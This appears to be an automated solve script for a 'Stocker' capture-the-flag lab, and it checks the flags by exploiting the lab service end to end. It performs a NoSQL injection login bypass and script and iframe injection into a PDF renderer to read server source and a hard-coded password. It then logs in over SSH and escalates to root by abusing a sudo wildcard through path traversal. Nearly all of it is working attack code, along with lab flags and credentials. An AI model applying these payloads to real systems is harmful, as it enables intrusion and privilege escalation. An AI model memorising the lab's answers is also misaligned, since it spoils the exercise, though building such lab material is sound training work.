#!/usr/bin/env python3
import os
import paramiko
import requests
import fitz

HOST=os.getenv("STOCKER_HOST","127.0.0.1")
HTTP=int(os.getenv("STOCKER_HTTP_PORT","18080"))
SSH=int(os.getenv("STOCKER_SSH_PORT","12222"))
BASE=f"http://{HOST}:{HTTP}"
USER_FLAG="TTP{stocker_user_6c2e9a41}"
ROOT_FLAG="TTP{stocker_root_91d4b7e3}"
PASSWORD="IHeardPassphrasesArePrettySecure"

def pdf_text(blob):
    doc=fitz.open(stream=blob,filetype="pdf")
    return "\n".join(page.get_text() for page in doc)

def make_order_pdf(session,title):
    order=session.post(BASE+"/api/order",headers={"Host":"dev.stocker.ttp"},json={
        "basket":[{"title":title,"description":"Training item","image":"red-cup.svg","price":32,"amount":1}]
    },timeout=20)
    assert order.status_code==200 and order.json().get("success"),order.text
    response=session.get(BASE+order.json()["url"],headers={"Host":"dev.stocker.ttp"},timeout=45)
    assert response.status_code==200 and response.content.startswith(b"%PDF"),response.status_code
    return response.content

def main():
    session=requests.Session()
    ip=session.get(BASE+"/",allow_redirects=False,timeout=20)
    assert ip.status_code==302 and ip.headers["Location"].startswith("http://stocker.ttp/")
    public=session.get(BASE+"/",headers={"Host":"stocker.ttp"},timeout=20)
    assert public.status_code==200 and "Make room for" in public.text and "Eleventy" in public.text
    assert session.get(BASE+"/site.css",headers={"Host":"stocker.ttp"}).status_code==200
    assert session.get(BASE+"/images/chair.svg",headers={"Host":"stocker.ttp"}).status_code==200

    login=session.post(BASE+"/login",headers={"Host":"dev.stocker.ttp","Content-Type":"application/json"},
        json={"username":{"$ne":None},"password":{"$ne":None}},allow_redirects=False,timeout=20)
    assert login.status_code in (302,303) and login.headers.get("Location")=="/stock",login.text
    stock=session.get(BASE+"/stock",headers={"Host":"dev.stocker.ttp"},timeout=20)
    assert stock.status_code==200 and "Current stock" in stock.text
    products=session.get(BASE+"/api/products",headers={"Host":"dev.stocker.ttp"},timeout=20).json()
    assert len(products)==4 and {p["title"] for p in products}=={"Axe","Red Cup","Wooden Chair","Desk Lamp"}

    normal=make_order_pdf(session,"Normal purchase order item")
    assert "Normal purchase order item" in pdf_text(normal)

    marker="STOCKER_PDF_SCRIPT_EXECUTED"
    injected=make_order_pdf(session,"<script>document.body.insertAdjacentHTML('beforeend','<p>"+marker+"</p>')</script>")
    assert marker in pdf_text(injected),"The PDF browser did not execute the submitted script"

    source=make_order_pdf(session,"<iframe src='file:///var/www/dev/index.js' width='1100' height='1400'></iframe>")
    source_text=pdf_text(source)
    assert "IHeardPassphrasesArePrettySecure" in source_text and "mongoose" in source_text,source_text[:800]

    protected=make_order_pdf(session,"<iframe src='file:///root/root.txt' width='1000' height='1000'></iframe>")
    assert ROOT_FLAG not in pdf_text(protected),"The web process can read the root-only file"

    client=paramiko.SSHClient()
    client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
    client.connect(HOST,port=SSH,username="angoose",password=PASSWORD,timeout=20,allow_agent=False,look_for_keys=False)
    _,stdout,stderr=client.exec_command("cat /home/angoose/user.txt",timeout=15)
    user_out=stdout.read().decode(errors="replace")
    user_err=stderr.read().decode(errors="replace")
    assert stdout.channel.recv_exit_status()==0 and USER_FLAG in user_out,(user_out,user_err)

    _,stdout,stderr=client.exec_command("sudo -n -l",timeout=15)
    sudo_out=stdout.read().decode(errors="replace")
    sudo_err=stderr.read().decode(errors="replace")
    assert stdout.channel.recv_exit_status()==0 and "/usr/bin/node /usr/local/scripts/*.js" in sudo_out,(sudo_out,sudo_err)

    source="process.stdout.write(String(process.getuid())+'|'+require('fs').readFileSync('/root/root.txt','utf8'))"
    sftp=client.open_sftp()
    with sftp.file("/tmp/stocker-proof.js","w") as handle:
        handle.write(source)
    sftp.close()
    _,stdout,stderr=client.exec_command("sudo -n /usr/bin/node /usr/local/scripts/../../../tmp/stocker-proof.js",timeout=20)
    root_out=stdout.read().decode(errors="replace")
    root_err=stderr.read().decode(errors="replace")
    root_status=stdout.channel.recv_exit_status()
    client.exec_command("rm -f /tmp/stocker-proof.js")
    client.close()
    assert root_status==0 and "0|"+ROOT_FLAG in root_out,(root_status,root_out,root_err)

    print("PASS: public discovery -> NoSQL login -> store/order -> Chromium script execution and local source disclosure -> SSH User -> sudo Node.js Root")

if __name__=="__main__":
    main()
